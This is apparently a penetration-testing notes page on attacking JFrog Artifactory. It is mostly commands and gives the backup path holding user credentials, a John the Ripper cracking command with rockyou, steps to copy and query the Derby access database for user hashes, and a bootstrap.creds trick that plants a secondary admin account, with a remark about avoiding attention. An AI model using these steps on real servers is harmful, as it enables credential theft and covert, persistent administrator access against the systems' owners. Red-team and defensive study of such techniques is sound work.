# Attack

## Compromise the Artifactory Backups

We could probably find the Artifactory backup and can get the username and encrypted password&#x20;

```bash
/opt/jfrog/artifactory/var/backup/access/access.backup.<datetime>.json
```

Once we get the username and encrypted password, we could use JTR or hashcat to bruteforce it

```bash
$ john derbyhash.txt --wordlist=/usr/share/wordlist/rockyou.txt
```

## Compromise the Artifactory Database

If we have the elevated privilege account access, we could copy the Artifactory database and use the database client command line to access the content of database

```bash
# Copy the derby database to tmp folder 
$ mkdir /tmp/hackeddb
$ sudo cp -r /opt/jfrog/artifactory/var/data/access/derby /tmp/hackeddb
$ sudo chmod 755 /tmp/hackeddb/derby
$ sudo rm /tmp/hackeddb/derby/*.lck

# Use ij which is Derby client to access the database
$ sudo /opt/jfrog/artifactory/app/third-party/java/bin/java -jar /opt/derby/db-derby-10.15.1.3-bin/lib/derbyrun.jar ij
ij version 10.15
ij> connect 'jdbc:derby:/tmp/hackeddb/derby';

# Select the user database
ij> select * from access_users;

# Once get the username and encrypted password, we could bruteforce it
```

## Add Secondary Admin Account

This method needs restarting Artifactory service. It may cause some attention

If you have the access to the following folder

```bash
/opt/jfrog/artifactory/var/etc/access
```

Create one fine named bootstrap.creds. The content of bootstrap.creds

```bash
# Username : jieliau
# Password : password

jieliau@*=password
```
